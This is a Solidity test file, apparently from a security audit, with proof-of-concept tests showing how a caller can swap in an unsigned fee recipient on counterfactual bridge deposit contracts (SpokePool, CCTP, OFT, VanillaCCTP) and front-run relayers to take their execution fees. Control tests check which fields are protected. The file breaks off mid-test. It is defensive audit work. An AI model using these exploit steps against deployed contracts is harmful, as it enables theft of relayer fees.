// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.0;

import { CounterfactualTestBase } from "./CounterfactualTestBase.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { SafeERC20 } from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import { CounterfactualChainConfig } from "../../../../contracts/periphery/counterfactual/CounterfactualBeacon.sol";
import { CounterfactualNonces } from "../../../../contracts/periphery/counterfactual/CounterfactualNonces.sol";
import { ICounterfactualBeacon } from "../../../../contracts/interfaces/ICounterfactualBeacon.sol";
import { ICounterfactualDeposit } from "../../../../contracts/interfaces/ICounterfactualDeposit.sol";
import { SponsoredCCTPInterface } from "../../../../contracts/interfaces/SponsoredCCTPInterface.sol";
import { SponsoredOFTInterface } from "../../../../contracts/interfaces/SponsoredOFTInterface.sol";
import { MintableERC20 } from "../../../../contracts/test/MockERC20.sol";
import {
    CounterfactualDepositSpokePool,
    SpokePoolRouteParams,
    SpokePoolSubmitterData
} from "../../../../contracts/periphery/counterfactual/CounterfactualDepositSpokePool.sol";
import { CounterfactualDepositSpokePoolTr } from "../../../../contracts/periphery/counterfactual/CounterfactualDepositSpokePoolTr.sol";
import {
    CounterfactualDepositCCTP,
    CCTPRouteParams,
    CCTPSubmitterData
} from "../../../../contracts/periphery/counterfactual/CounterfactualDepositCCTP.sol";
import {
    CounterfactualDepositOFT,
    OFTRouteParams,
    OFTSubmitterData
} from "../../../../contracts/periphery/counterfactual/CounterfactualDepositOFT.sol";
import {
    CounterfactualDepositVanillaCCTP,
    VanillaCCTPRouteParams,
    VanillaCCTPSubmitterData
} from "../../../../contracts/periphery/counterfactual/CounterfactualDepositVanillaCCTP.sol";
import {
    WithdrawImplementation,
    WithdrawParams
} from "../../../../contracts/periphery/counterfactual/WithdrawImplementation.sol";
import { AdminWithdrawManager } from "../../../../contracts/periphery/counterfactual/AdminWithdrawManager.sol";

/// @notice Mock SpokePool: records deposit args; pulls ERC20 via transferFrom, else requires matching msg.value.
contract BhMockSpokePool {
    using SafeERC20 for IERC20;

    uint256 public callCount;
    uint256 public lastInputAmount;
    uint256 public lastMsgValue;

    function deposit(
        bytes32,
        bytes32,
        bytes32 inputToken,
        bytes32,
        uint256 inputAmount,
        uint256,
        uint256,
        bytes32,
        uint32,
        uint32,
        uint32,
        bytes calldata
    ) external payable {
        if (msg.value > 0) {
            require(msg.value == inputAmount, "msg.value mismatch");
        } else {
            IERC20(address(uint160(uint256(inputToken)))).safeTransferFrom(msg.sender, address(this), inputAmount);
        }
        lastInputAmount = inputAmount;
        lastMsgValue = msg.value;
        callCount++;
    }
}

/// @notice Mock SponsoredCCTPSrcPeriphery.
contract BhMockCCTPPeriphery {
    using SafeERC20 for IERC20;

    uint256 public lastAmount;

    function depositForBurn(SponsoredCCTPInterface.SponsoredCCTPQuote memory quote, bytes memory) external {
        IERC20(address(uint160(uint256(quote.burnToken)))).safeTransferFrom(msg.sender, address(this), quote.amount);
        lastAmount = quote.amount;
    }
}

/// @notice Mock SponsoredOFTSrcPeriphery (exposes TOKEN() like the real one).
contract BhMockOFTPeriphery {
    using SafeERC20 for IERC20;

    // solhint-disable-next-line var-name-mixedcase
    address public immutable TOKEN;
    uint256 public lastAmount;

    constructor(IERC20 t) {
        TOKEN = address(t);
    }

    function deposit(SponsoredOFTInterface.Quote calldata quote, bytes calldata) external payable {
        IERC20(TOKEN).safeTransferFrom(msg.sender, address(this), quote.signedParams.amountLD);
        lastAmount = quote.signedParams.amountLD;
    }
}

/// @notice Mock Circle CCTP v2 TokenMessenger.
contract BhMockMessengerV2 {
    using SafeERC20 for IERC20;

    uint256 public lastAmount;

    function depositForBurn(uint256 amount, uint32, bytes32, address burnToken, bytes32, uint256, uint32) external {
        IERC20(burnToken).safeTransferFrom(msg.sender, address(this), amount);
        lastAmount = amount;
    }

    function depositForBurnWithHook(
        uint256 amount,
        uint32,
        bytes32,
        address burnToken,
        bytes32,
        uint256,
        uint32,
        bytes calldata
    ) external {
        IERC20(burnToken).safeTransferFrom(msg.sender, address(this), amount);
        lastAmount = amount;
    }
}

/**
 * BLACKHEART MISSION 11 — independent adversarial verification.
 *
 * The execution fee on a counterfactual deposit is paid to a caller-supplied
 * `executionFeeRecipient` that is neither merkle-committed nor bound in any EIP-712
 * signature. These tests prove recipient substitution (fee theft) across all five
 * leaves, exercise the surrounding edge cases, and confirm the AdminWithdrawManager
 * control is NOT vulnerable. All local, deterministic, no fork.
 */
contract BlackheartM11AdversarialTest is CounterfactualTestBase {
    BhMockSpokePool spokePool;
    BhMockCCTPPeriphery cctpPeriph;
    BhMockOFTPeriphery oftPeriph;
    BhMockMessengerV2 messenger;
    MintableERC20 usdc;
    MintableERC20 usdt;
    address weth;

    CounterfactualDepositSpokePool spokeImpl;
    CounterfactualDepositSpokePoolTr spokeTrImpl;
    CounterfactualDepositCCTP cctpImpl;
    CounterfactualDepositOFT oftImpl;
    CounterfactualDepositVanillaCCTP vanillaImpl;

    address attacker = makeAddr("attacker");
    address altRecipient = makeAddr("altRecipient");

    address constant NATIVE_SENTINEL = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;

    bytes4 constant USDC_GETTER = ICounterfactualBeacon.usdc.selector;
    bytes4 constant USDT_GETTER = ICounterfactualBeacon.usdt.selector;

    bytes32 constant EXECUTE_DEPOSIT_TYPEHASH =
        keccak256(
            "ExecuteDeposit(address clone,bytes32 routeParamsHash,bytes32 nonce,uint256 inputAmount,uint256 outputAmount,bytes32 exclusiveRelayer,uint32 exclusivityDeadline,uint32 quoteTimestamp,uint32 fillDeadline,uint32 signatureDeadline,uint256 executionFee)"
        );
    bytes32 constant EXECUTE_CCTP_TYPEHASH =
        keccak256("ExecuteCCTP(bytes32 routeParamsHash,bytes32 nonce,uint256 executionFee,uint32 signatureDeadline)");
    bytes32 constant EXECUTE_OFT_TYPEHASH =
        keccak256("ExecuteOFT(bytes32 routeParamsHash,bytes32 nonce,uint256 executionFee,uint32 signatureDeadline)");
    bytes32 constant EXECUTE_VANILLA_CCTP_TYPEHASH =
        keccak256(
            "ExecuteVanillaCCTP(bytes32 routeParamsHash,bytes32 nonce,uint256 amount,uint256 executionFee,uint256 maxFeeCctp,uint32 minFinalityThreshold,uint32 signatureDeadline)"
        );

    bytes32 constant N1 = keccak256("n1");
    bytes32 constant N2 = keccak256("n2");

    function setUp() public {
        _setUpCore();
        spokePool = new BhMockSpokePool();
        cctpPeriph = new BhMockCCTPPeriphery();
        messenger = new BhMockMessengerV2();
        usdc = new MintableERC20("USDC", "USDC", 6);
        usdt = new MintableERC20("USDT", "USDT", 6);
        weth = makeAddr("weth");
        oftPeriph = new BhMockOFTPeriphery(IERC20(address(usdt)));

        CounterfactualChainConfig memory cfg = _baseConfig();
        cfg.spokePool = address(spokePool);
        cfg.wrappedNativeToken = weth;
        cfg.nativeToken = NATIVE_SENTINEL;
        cfg.cctpSrcPeriphery = address(cctpPeriph);
        cfg.cctpSourceDomain = 0;
        cfg.cctpTokenMessenger = address(messenger);
        cfg.oftSrcPeriphery = address(oftPeriph);
        cfg.oftSrcEid = 30101;
        cfg.usdc = address(usdc);
        cfg.usdt = address(usdt);
        cfg.usdcCctpMaxExecutionFee = 5e6;
        cfg.usdcCctpMaxFeeBps = 100;
        cfg.usdtOftMaxExecutionFee = 5e6;
        cfg.usdcSpokePoolMaxExecutionFee = 1e6;
        cfg.usdtSpokePoolMaxExecutionFee = 1e6;
        cfg.wethSpokePoolMaxExecutionFee = 0.01 ether;
        _deployBeacon(cfg);

        spokeImpl = new CounterfactualDepositSpokePool();
        spokeTrImpl = new CounterfactualDepositSpokePoolTr();
        cctpImpl = new CounterfactualDepositCCTP();
        oftImpl = new CounterfactualDepositOFT();
        vanillaImpl = new CounterfactualDepositVanillaCCTP();

        usdc.mint(user, 1000e6);
        usdt.mint(user, 1000e6);
        vm.deal(user, 100 ether);
    }

    // ------------------------------------------------------------------ deploy

    function _deploy(bytes memory route, address impl) internal returns (address proxy, bytes32[] memory proof) {
        bytes32[] memory leaves = new bytes32[](2);
        leaves[0] = _leaf(impl, route);
        leaves[1] = keccak256("padding");
        bytes32 root = merkle.getRoot(leaves);
        proof = merkle.getProof(leaves, 0);
        proxy = factory.deploy(bytes32(uint256(uint160(impl))), root);
    }

    // ------------------------------------------------------------------ routes

    function _spokeRoute(bytes4 tokenGetter) internal returns (bytes memory) {
        return
            abi.encode(
                SpokePoolRouteParams({
                    inputTokenGetter: tokenGetter,
                    destinationChainId: 42161,
                    outputToken: bytes32(uint256(uint160(address(usdc)))),
                    recipient: bytes32(uint256(uint160(makeAddr("recipient")))),
                    message: "",
                    checkStableExchangeRate: true,
                    stableExchangeRate: 1e18,
                    maxExecutionFeeGetter: tokenGetter == USDC_GETTER
                        ? ICounterfactualBeacon.usdcSpokePoolMaxExecutionFee.selector
                        : ICounterfactualBeacon.usdtSpokePoolMaxExecutionFee.selector,
                    maxFeeBps: 500
                })
            );
    }

    function _cctpRoute() internal returns (bytes memory) {
        return
            abi.encode(
                CCTPRouteParams({
                    destinationDomain: 3,
                    mintRecipient: bytes32(uint256(uint160(makeAddr("mintRecipient")))),
                    destinationCaller: bytes32(uint256(uint160(makeAddr("caller")))),
                    cctpMaxFeeBps: 100,
                    minFinalityThreshold: 1000,
                    maxBpsToSponsor: 500,
                    maxUserSlippageBps: 50,
                    finalRecipient: bytes32(uint256(uint160(makeAddr("finalRecipient")))),
                    finalToken: bytes32(uint256(uint160(address(usdc)))),
                    destinationDex: 0,
                    accountCreationMode: 0,
                    executionMode: 0,
                    actionData: "",
                    maxExecutionFeeGetter: ICounterfactualBeacon.usdcCctpMaxExecutionFee.selector
                })
            );
    }

    function _oftRoute() internal returns (bytes memory) {
        return
            abi.encode(
                OFTRouteParams({
                    peripheryGetter: ICounterfactualBeacon.oftSrcPeriphery.selector,
                    dstEid: 30362,
                    destinationHandler: bytes32(uint256(uint160(makeAddr("handler")))),
                    maxOftFeeBps: 100,
                    lzReceiveGasLimit: 200000,
                    lzComposeGasLimit: 500000,
                    maxBpsToSponsor: 500,
                    maxUserSlippageBps: 50,
                    finalRecipient: bytes32(uint256(uint160(makeAddr("finalRecipient")))),
                    finalToken: bytes32(uint256(uint160(address(usdt)))),
                    destinationDex: 0,
                    accountCreationMode: 0,
                    executionMode: 0,
                    refundRecipient: makeAddr("refund"),
                    actionData: "",
                    maxExecutionFeeGetter: ICounterfactualBeacon.usdtOftMaxExecutionFee.selector
                })
            );
    }

    function _vanillaRoute() internal returns (bytes memory) {
        return
            abi.encode(
                VanillaCCTPRouteParams({
                    destinationDomain: 3,
                    mintRecipient: bytes32(uint256(uint160(makeAddr("mintRecipient")))),
                    destinationCaller: bytes32(uint256(uint160(makeAddr("caller")))),
                    hookData: "",
                    maxExecutionFeeGetter: ICounterfactualBeacon.usdcCctpMaxExecutionFee.selector,
                    cctpMaxFeeBpsGetter: ICounterfactualBeacon.usdcCctpMaxFeeBps.selector
                })
            );
    }

    // ------------------------------------------------------------------ submitter builders (sign exactly like the backend)

    function _spokeSubmitter(
        address proxy,
        bytes memory route,
        uint256 inputAmount,
        uint256 outputAmount,
        uint256 fee,
        bytes32 nonce,
        uint32 deadline,
        address recipient
    ) internal view returns (bytes memory) {
        bytes32 structHash = keccak256(
            abi.encode(
                EXECUTE_DEPOSIT_TYPEHASH,
                proxy,
                keccak256(route),
                nonce,
                inputAmount,
                outputAmount,
                bytes32(0),
                uint32(0),
                uint32(block.timestamp),
                uint32(block.timestamp) + 3600,
                deadline,
                fee
            )
        );
        bytes memory sig = _sign(signerPk, _domainSeparator("CounterfactualDepositSpokePool", proxy), structHash);
        return
            abi.encode(
                SpokePoolSubmitterData({
                    inputAmount: inputAmount,
                    outputAmount: outputAmount,
                    exclusiveRelayer: bytes32(0),
                    exclusivityDeadline: 0,
                    executionFeeRecipient: recipient,
                    nonce: nonce,
                    quoteTimestamp: uint32(block.timestamp),
                    fillDeadline: uint32(block.timestamp) + 3600,
                    signatureDeadline: deadline,
                    executionFee: fee,
                    signature: sig
                })
            );
    }

    function _cctpSubmitter(
        address proxy,
        bytes memory route,
        uint256 amount,
        uint256 fee,
        bytes32 nonce,
        uint32 deadline,
        address recipient
    ) internal view returns (bytes memory) {
        bytes32 structHash = keccak256(
            abi.encode(EXECUTE_CCTP_TYPEHASH, keccak256(route), nonce, fee, deadline)
        );
        bytes memory sig = _sign(signerPk, _domainSeparator("CounterfactualDepositCCTP", proxy), structHash);
        return
            abi.encode(
                CCTPSubmitterData({
                    amount: amount,
                    executionFeeRecipient: recipient,
                    nonce: nonce,
                    cctpDeadline: block.timestamp + 1 hours,
                    executionFee: fee,
                    signatureDeadline: deadline,
                    peripherySignature: "periphery-sig",
                    counterfactualSignature: sig
                })
            );
    }

    function _oftSubmitter(
        address proxy,
        bytes memory route,
        uint256 amount,
        uint256 fee,
        bytes32 nonce,
        uint32 deadline,
        address recipient
    ) internal view returns (bytes memory) {
        bytes32 structHash = keccak256(
            abi.encode(EXECUTE_OFT_TYPEHASH, keccak256(route), nonce, fee, deadline)
        );
        bytes memory sig = _sign(signerPk, _domainSeparator("CounterfactualDepositOFT", proxy), structHash);
        return
            abi.encode(
                OFTSubmitterData({
                    amount: amount,
                    executionFeeRecipient: recipient,
                    nonce: nonce,
                    oftDeadline: block.timestamp + 1 hours,
                    executionFee: fee,
                    signatureDeadline: deadline,
                    peripherySignature: "periphery-sig",
                    counterfactualSignature: sig
                })
            );
    }

    function _vanillaSubmitter(
        address proxy,
        bytes memory route,
        uint256 amount,
        uint256 fee,
        bytes32 nonce,
        uint32 deadline,
        address recipient
    ) internal view returns (bytes memory) {
        bytes32 structHash = keccak256(
            abi.encode(EXECUTE_VANILLA_CCTP_TYPEHASH, keccak256(route), nonce, amount, fee, 1e5, 1000, deadline)
        );
        bytes memory sig = _sign(signerPk, _domainSeparator("CounterfactualVanillaCCTP", proxy), structHash);
        return
            abi.encode(
                VanillaCCTPSubmitterData({
                    amount: amount,
                    executionFeeRecipient: recipient,
                    nonce: nonce,
                    executionFee: fee,
                    maxFeeCctp: 1e5,
                    minFinalityThreshold: 1000,
                    signatureDeadline: deadline,
                    counterfactualSignature: sig
                })
            );
    }

    /// @dev Swap only the recipient inside an encoded submitter blob (the attacker's whole move).
    function _spokeBlob(bytes memory blob, address r) internal pure returns (bytes memory) {
        SpokePoolSubmitterData memory s = abi.decode(blob, (SpokePoolSubmitterData));
        s.executionFeeRecipient = r;
        return abi.encode(s);
    }

    function _cctpBlob(bytes memory blob, address r) internal pure returns (bytes memory) {
        CCTPSubmitterData memory s = abi.decode(blob, (CCTPSubmitterData));
        s.executionFeeRecipient = r;
        return abi.encode(s);
    }

    function _oftBlob(bytes memory blob, address r) internal pure returns (bytes memory) {
        OFTSubmitterData memory s = abi.decode(blob, (OFTSubmitterData));
        s.executionFeeRecipient = r;
        return abi.encode(s);
    }

    function _vanillaBlob(bytes memory blob, address r) internal pure returns (bytes memory) {
        VanillaCCTPSubmitterData memory s = abi.decode(blob, (VanillaCCTPSubmitterData));
        s.executionFeeRecipient = r;
        return abi.encode(s);
    }

    // =================================================================== TESTS

    // ---------- 1. SpokePool (ERC-20) ----------
    function test_spoke_recipientSubstitution_stealsFee() public {
        bytes memory route = _spokeRoute(USDC_GETTER);
        (address proxy, bytes32[] memory proof) = _deploy(route, address(spokeImpl));
        uint256 fee = 1e6;
        bytes memory honest = _spokeSubmitter(proxy, route, 100e6, 98e6, fee, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(spokeImpl), route, _spokeBlob(honest, attacker), proof);

        assertEq(usdc.balanceOf(attacker), fee, "attacker took SpokePool fee");
        assertEq(usdc.balanceOf(relayer), 0, "relayer got nothing");
        assertEq(spokePool.lastInputAmount(), 100e6 - fee, "deposit amount correct");
    }

    // ---------- 2. SpokePoolTr (Tron variant, USDT route) ----------
    function test_spokeTr_recipientSubstitution_stealsFee() public {
        bytes memory route = _spokeRoute(USDT_GETTER);
        (address proxy, bytes32[] memory proof) = _deploy(route, address(spokeTrImpl));
        uint256 fee = 1e6;
        bytes memory honest = _spokeSubmitter(proxy, route, 100e6, 98e6, fee, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdt.transfer(proxy, 100e6);

        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(spokeTrImpl), route, _spokeBlob(honest, attacker), proof);

        assertEq(usdt.balanceOf(attacker), fee, "attacker took SpokePoolTr fee");
        assertEq(usdt.balanceOf(relayer), 0, "relayer got nothing");
    }

    // ---------- 3. CCTP ----------
    function test_cctp_recipientSubstitution_stealsFee() public {
        bytes memory route = _cctpRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(cctpImpl));
        uint256 fee = 1e6;
        bytes memory honest = _cctpSubmitter(proxy, route, 100e6, fee, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(cctpImpl), route, _cctpBlob(honest, attacker), proof);

        assertEq(usdc.balanceOf(attacker), fee, "attacker took CCTP fee");
        assertEq(usdc.balanceOf(relayer), 0, "relayer got nothing");
        assertEq(cctpPeriph.lastAmount(), 100e6 - fee, "burn amount correct");
    }

    // ---------- 4. OFT ----------
    function test_oft_recipientSubstitution_stealsFee() public {
        bytes memory route = _oftRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(oftImpl));
        uint256 fee = 1e6;
        bytes memory honest = _oftSubmitter(proxy, route, 100e6, fee, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdt.transfer(proxy, 100e6);

        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(oftImpl), route, _oftBlob(honest, attacker), proof);

        assertEq(usdt.balanceOf(attacker), fee, "attacker took OFT fee");
        assertEq(usdt.balanceOf(relayer), 0, "relayer got nothing");
    }

    // ---------- 5. VanillaCCTP ----------
    function test_vanilla_recipientSubstitution_stealsFee() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        uint256 fee = 1e6;
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, fee, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, _vanillaBlob(honest, attacker), proof);

        assertEq(usdc.balanceOf(attacker), fee, "attacker took VanillaCCTP fee");
        assertEq(usdc.balanceOf(relayer), 0, "relayer got nothing");
    }

    // ---------- 6. SpokePool NATIVE route: attacker steals ETH fee ----------
    function test_spoke_nativeRoute_stealsNativeFee() public {
        bytes memory route = _spokeRoute(ICounterfactualBeacon.nativeToken.selector);
        (address proxy, bytes32[] memory proof) = _deploy(route, address(spokeImpl));
        uint256 fee = 0.001 ether;
        bytes memory honest = _spokeSubmitter(proxy, route, 1 ether, 0.99 ether, fee, N1, uint32(block.timestamp) + 3600, relayer);
        vm.deal(proxy, 1 ether);

        uint256 attackerBefore = attacker.balance;
        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(spokeImpl), route, _spokeBlob(honest, attacker), proof);

        assertEq(attacker.balance - attackerBefore, fee, "attacker took native fee");
        assertEq(relayer.balance, 0, "relayer got nothing");
    }

    // ---------- 7. Honest relayer reverts after front-run (nonce consumed) ----------
    function test_vanilla_relayerRevertsAfterFrontrun() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        uint256 fee = 1e6;
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, fee, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, _vanillaBlob(honest, attacker), proof);

        vm.prank(relayer);
        vm.expectRevert(CounterfactualNonces.InvalidNonce.selector);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, honest, proof);
    }

    // ---------- 8. Control: signed AMOUNT is bound -> tampering reverts ----------
    function test_vanilla_changedSignedAmount_reverts() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, 1e6, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        VanillaCCTPSubmitterData memory sd = abi.decode(honest, (VanillaCCTPSubmitterData));
        sd.amount = 100e6 - 1;
        vm.prank(attacker);
        vm.expectRevert(CounterfactualDepositVanillaCCTP.InvalidSignature.selector);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, abi.encode(sd), proof);
    }

    // ---------- 9. Control: signed FEE is bound -> inflating fee reverts ----------
    function test_vanilla_changedSignedFee_reverts() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, 1e6, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        VanillaCCTPSubmitterData memory sd = abi.decode(honest, (VanillaCCTPSubmitterData));
        sd.executionFee = 2e6; // signed -> breaks
        vm.prank(attacker);
        vm.expectRevert(CounterfactualDepositVanillaCCTP.InvalidSignature.selector);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, abi.encode(sd), proof);
    }

    // ---------- 10. Control: route tampering cannot reach the signature check (proof fails first) ----------
    function test_vanilla_changedRoute_reverts() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, 1e6, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        // Changing the route changes keccak(params) -> the leaf no longer matches activeRoot -> InvalidProof.
        VanillaCCTPRouteParams memory rp = abi.decode(route, (VanillaCCTPRouteParams));
        rp.destinationDomain = 7;
        vm.prank(attacker);
        vm.expectRevert(); // merkle proof fails before signature is even checked
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), abi.encode(rp), honest, proof);
    }

    // ---------- 10b. Control: route tampering WITH a valid proof reverts at the signature ----------
    function test_vanilla_changedRouteWithValidProof_revertsAtSignature() public {
        bytes memory route = _vanillaRoute();
        bytes memory honest = _vanillaSubmitter(proxyFor(route), route, 100e6, 1e6, N1, uint32(block.timestamp) + 3600, relayer);

        // Commit a DIFFERENT route in the tree so the proof is valid, but sign for the original route.
        VanillaCCTPRouteParams memory rp = abi.decode(route, (VanillaCCTPRouteParams));
        rp.destinationDomain = 7;
        bytes memory route2 = abi.encode(rp);
        (address proxy2, bytes32[] memory proof2) = _deploy(route2, address(vanillaImpl));
        vm.prank(user);
        usdc.transfer(proxy2, 100e6);

        vm.prank(attacker);
        vm.expectRevert(CounterfactualDepositVanillaCCTP.InvalidSignature.selector);
        ICounterfactualDeposit(proxy2).execute(address(vanillaImpl), route2, honest, proof2);
    }

    /// @dev Deploy a throwaway clone just to obtain the deterministic address for a given route.
    function proxyFor(bytes memory route) internal returns (address) {
        (address p, ) = _deploy(route, address(vanillaImpl));
        return p;
    }

    // ---------- 11. Control: expired signature reverts ----------
    function test_vanilla_expiredSignature_reverts() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        uint32 deadline = uint32(block.timestamp) - 1;
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, 1e6, N1, deadline, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        vm.prank(attacker);
        vm.expectRevert(CounterfactualDepositVanillaCCTP.SignatureExpired.selector);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, honest, proof);
    }

    // ---------- 12. Control: invalid signature (wrong signer) reverts ----------
    function test_vanilla_invalidSigner_reverts() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        uint256 wrongPk = 0xB0B;
        bytes32 structHash = keccak256(
            abi.encode(
                EXECUTE_VANILLA_CCTP_TYPEHASH,
                keccak256(route),
                N1,
                uint256(100e6),
                uint256(1e6),
                uint256(1e5),
                uint32(1000),
                uint32(block.timestamp) + 3600
            )
        );
        bytes memory sig = _sign(wrongPk, _domainSeparator("CounterfactualVanillaCCTP", proxy), structHash);
        bytes memory bad = abi.encode(
            VanillaCCTPSubmitterData({
                amount: 100e6,
                executionFeeRecipient: attacker,
                nonce: N1,
                executionFee: 1e6,
                maxFeeCctp: 1e5,
                minFinalityThreshold: 1000,
                signatureDeadline: uint32(block.timestamp) + 3600,
                counterfactualSignature: sig
            })
        );
        vm.prank(user);
        usdc.transfer(proxy, 100e6);
        vm.prank(attacker);
        vm.expectRevert(CounterfactualDepositVanillaCCTP.InvalidSignature.selector);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, bad, proof);
    }

    // ---------- 13. Control: nonce replay reverts ----------
    function test_vanilla_nonceReplay_reverts() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, 1e6, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);
        vm.prank(relayer);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, honest, proof);

        // Re-fund and replay the same signed payload -> InvalidNonce.
        vm.prank(user);
        usdc.transfer(proxy, 100e6);
        vm.prank(relayer);
        vm.expectRevert(CounterfactualNonces.InvalidNonce.selector);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, honest, proof);
    }

    // ---------- 14. Zero fee: no fee paid, no theft possible ----------
    function test_vanilla_zeroFee_noFeePaid() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, 0, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, _vanillaBlob(honest, attacker), proof);
        assertEq(usdc.balanceOf(attacker), 0, "no fee to steal");
        assertEq(messenger.lastAmount(), 100e6, "full amount bridged");
    }

    // ---------- 15. Fee above cap reverts (bound respected) ----------
    function test_vanilla_feeAboveCap_reverts() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        // cap is 5e6; sign a 6e6 fee (valid signature) but it exceeds the beacon cap.
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, 6e6, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);
        vm.prank(attacker);
        vm.expectRevert(CounterfactualDepositVanillaCCTP.MaxExecutionFee.selector);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, honest, proof);
    }

    // ---------- 16. Zero-address recipient: the fee transfer reverts (DoS/griefing variant) ----------
    function test_vanilla_zeroRecipient_reverts() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        uint256 fee = 1e6;
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, fee, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        // An attacker who sets recipient = 0x0 only reverts their own tx (standard ERC20); the payload
        // remains usable by anyone else, so this is not an additional griefing vector.
        vm.prank(attacker);
        vm.expectRevert();
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, _vanillaBlob(honest, address(0)), proof);

        // The honest relayer can still land it afterwards.
        vm.prank(relayer);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, honest, proof);
        assertEq(usdc.balanceOf(relayer), fee, "honest relayer still paid");
    }

    // ---------- 17. Multiple competing submissions: first lands, second reverts ----------
    function test_vanilla_competingSubmissions_firstWins() public {
        bytes memory route = _vanillaRoute();
        (address proxy, bytes32[] memory proof) = _deploy(route, address(vanillaImpl));
        uint256 fee = 1e6;
        bytes memory honest = _vanillaSubmitter(proxy, route, 100e6, fee, N1, uint32(block.timestamp) + 3600, relayer);
        vm.prank(user);
        usdc.transfer(proxy, 100e6);

        // Two attackers race the same signed payload; the first mined tx takes the fee.
        address attacker2 = makeAddr("attacker2");
        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, _vanillaBlob(honest, attacker), proof);

        vm.prank(attacker2);
        vm.expectRevert(CounterfactualNonces.InvalidNonce.selector);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, _vanillaBlob(honest, attacker2), proof);

        assertEq(usdc.balanceOf(attacker), fee, "first competitor wins");
        assertEq(usdc.balanceOf(attacker2), 0, "second gets nothing");
    }

    // ---------- 18. Control: AdminWithdrawManager forces payment to leaf user ----------
    function test_adminWithdrawManager_recipientNotSubstitutable() public {
        AdminWithdrawManager manager = new AdminWithdrawManager(makeAddr("mo"), makeAddr("dw"), signer);
        address wdUser = makeAddr("wdUser");
        bytes memory wp = abi.encode(WithdrawParams({ admin: address(manager), user: wdUser }));
        bytes32[] memory leaves = new bytes32[](2);
        leaves[0] = _leaf(address(withdrawImpl), wp);
        leaves[1] = keccak256("pad");
